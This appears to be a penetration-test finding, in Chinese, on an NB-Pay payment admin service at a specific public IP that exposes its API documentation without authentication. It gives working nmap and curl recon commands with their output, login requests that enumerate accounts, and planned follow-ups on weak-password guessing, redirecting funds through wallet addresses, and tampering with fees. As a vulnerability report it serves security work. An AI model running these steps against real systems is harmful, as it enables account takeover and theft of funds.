# NB-Pay「支付总后台」(:8891 /new-pay-admin) 文档面未鉴权暴露

## 0. 结论
同主机 `34.92.225.127` 的 `8891` 端口独立运行 NB-Pay「支付总后台服务端」（Spring Boot），
context path `/new-pay-admin`。该服务对公网零认证暴露：
- OpenAPI 3.0.3：`/new-pay-admin/v3/api-docs` → 200 / 331,160 B，`paths` 301 条、`components.schemas` 290 个、`tags` 31 个
- Swagger 2.0：`/new-pay-admin/v2/api-docs` → 200 / 386,139 B，`paths` 同为 301（排除单点漏配）
- knife4j 在线调试台：`/new-pay-admin/doc.html` → 200 / 1,766 B（knife4j-vue webjars，可直接调试 301 个接口）

泄露内容为平台级资金后台的完整接口地图（商户列表与重置密码/GooglePin、商户钱包地址与汇率、
提现审核同意/拒绝、钱包余额调整、手续费配置、APP 版本发布、文件上传等），
但业务接口本身有统一会话鉴权，匿名调用统一返回 HTTP 200 + `code=4000`。
故本漏洞应定性为**信息暴露（暴露面/白盒化）**，而非「后台已被非预期操作」。

## 1. 前置条件
- `8891/tcp` 公网可达；裸 IP + 端口直连即可，无需 Host 头 / SNI / 证书。
- 零凭据：不需要 Cookie / Token / Authorization / 签名头。
- 执行机有系统代理时必须 `curl --noproxy '*'`，否则会拿到代理页或挑战页，造成假 200 / 假 JSON。

## 2. 端口与前缀发现
```bash
nmap -n -Pn -p- --min-rate 2000 34.92.225.127
```
同一台主机实测到多套独立文档面，别以偏概全：

| 端口 | context path | 角色 | 规模 |
|---|---|---|---|
| 8891 | `/new-pay-admin` | 支付总后台（本条目） | 301 path / 290 schema / 31 tag |
| 8771 | `/web-site-admin` | 官网管理后台 | 115 path |
| 8892 | `/merchant-admin` | 商户后台 | 119 path / 134 schema |
| 8893 | `/` | 商户上分/下分回调 API | 4 path |

另一个入口来源：主站前端 bundle 里 grep 硬编码的后端地址与端口。

## 3. 文档三连（四项齐才判命中：status + size + content-type + JSON 可解析）
```bash
B=http://34.92.225.127:8891/new-pay-admin

curl -sS --noproxy '*' -o oa.json -w '%{http_code} %{size_download} %{content_type}\n' $B/v3/api-docs
curl -sS --noproxy '*' -o s2.json -w '%{http_code} %{size_download}\n' $B/v2/api-docs
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' $B/doc.html
```
实测回显：
```
200 331160 application/json      # v3/api-docs
200 386139                       # v2/api-docs
200                              # doc.html (knife4j UI)
```
规模判定（不要只数文件大小）：
```bash
python3 -c "import json;d=json.load(open('oa.json'));print(d['info']['title'],len(d['paths']),len(d['components']['schemas']),len(d.get('tags',[])))"
# 支付总后台服务端 301 290 31
```
`v3.json` 头部：`{"openapi":"3.0.3","info":{"title":"支付总后台服务端","contact":{"name":"new-pay-admin"},"version":"v1.0.0"},"servers":[{"url":"http://34.92.225.127:8891"}], ... paths=301}`
`s2.json` 头部：`{"swagger":"2.0","host":"34.92.225.127:8891", ... paths=301}`

## 4. 抽资金类接口与字段
```bash
python3 - <<'EOF'
import json, re
d = json.load(open('oa.json'))
kw = re.compile(r'wallet|withdraw|review|rate|conf|fee|recharge|merchant|balance|google|password', re.I)
for p, v in d['paths'].items():
    if kw.search(p):
        print([m.upper() for m in v], p)
EOF
```
`components.schemas` 中可见的敏感字段（示例）：
`merchantwalletaddress`、`fromWalletAddress`、`toWalletAddress`、`rate`、`confValue`、
`amount`、`orderstate`、`userId`、`handling-fee`、`withdraw-review`（提现审核）、商户应用配置、充值汇率等。

31 个 tag 中与资金/配置直接相关的分组：「商户充值接口API」「商户提现接口API」「财务管理API」
「商户手续费配置接口API」等。

这些字段把「下单能否指定收款地址」「费率/手续费能否被调用方控制」「提现审核状态机怎么转」
直接变成可测点，是对支付后台协议逆向的替代品。

## 5. 业务层鉴权对照（关键：区分「文档暴露」与「后台失守」）
```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  $B/api/withdraw/v1/review
```
```json
{"code":4000,"msg":"当前登录过期，请重新登录！","data":null}
```
301 条 path 逐条匿名实测结果一致 ⇒ 结论应写成
**「未鉴权暴露完整接口地图，为后续非预期调用/验签绕过提供暴露面」**，
不能写成「后台已被非预期访问验证」。严重度按资料价值定 medium 更恰当。
注意返回码是 HTTP 200，只扫状态码的工具会漏判/误判。

## 6. 配套登录接口：账号枚举 oracle（finding 620 新增）
登录接口本身不需要会话即可访问，且返回 body.code 可区分「账号不存在」与「密码错误」：

```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"loginAccount":"admin","passWord":"admin","verificationCode":"123456"}' \
  $B/api/login/v1/login
# → {"code":4002,"msg":"登录密码错误！","data":null}         账号存在、密码错

curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"loginAccount":"zzq_noexist_91731","passWord":"admin","verificationCode":"123456"}' \
  $B/api/login/v1/login
# → {"code":4001,"msg":"账号输入有误，用户不存在！","data":null}   账号不存在
```
判据：**4001 = 账号不存在；4002 = 账号存在但密码错**，两者都是 HTTP 200。
据此可先确认管理员账号列表（`admin` 已确认存在），再做定向弱口令验证——
须授权、限速、单目标小字典，不要无脑爆破以免触发风控或锁号。

## 7. 判据与坑
- 判据四项：HTTP 200 + 合理体积（几十~几百 KB）+ `application/json` + `json.loads` 成功且含 `openapi`/`swagger` 键。
  只看 200 会被 SPA fallback 和代理页骗。
- 404 时依次换路径：`/new-pay-admin/v3/api-docs`、`/new-pay-admin/v2/api-docs`、
  `/new-pay-admin/swagger-resources`、`/new-pay-admin/doc.html`、`/new-pay-admin/swagger-ui/index.html`。
  漏掉 context path 是最常见的假阴性。
- 端口不固定；换实例先全端口扫描。
- 同主机常有多个文档面，逐个端口、逐个前缀验（本实例 8771/8892/8893 各有一套）。
- 把 `code=4000` 读成「接口正常」是常见误判：它是全局登录拦截，不是业务成功。

## 8. 后续方向（需授权）
以文档给出的必填参数与字段名作为输入集，评估：
1) 各后台接口的垂直/水平访问控制（是否仅凭会话不校验角色）；
2) 验签/加密参数是否可复用或绕过；
3) `walletAddress` 类字段在请求侧是否可改写 → 资金改向；
4) `rate`/`handling-fee` 写接口是否可越权篡改；
5) 用第 6 节枚举出的真实账号做定向弱口令验证。
涉及资金的操作须限流、留有回滚方案并单独留证（C:H/I:H）。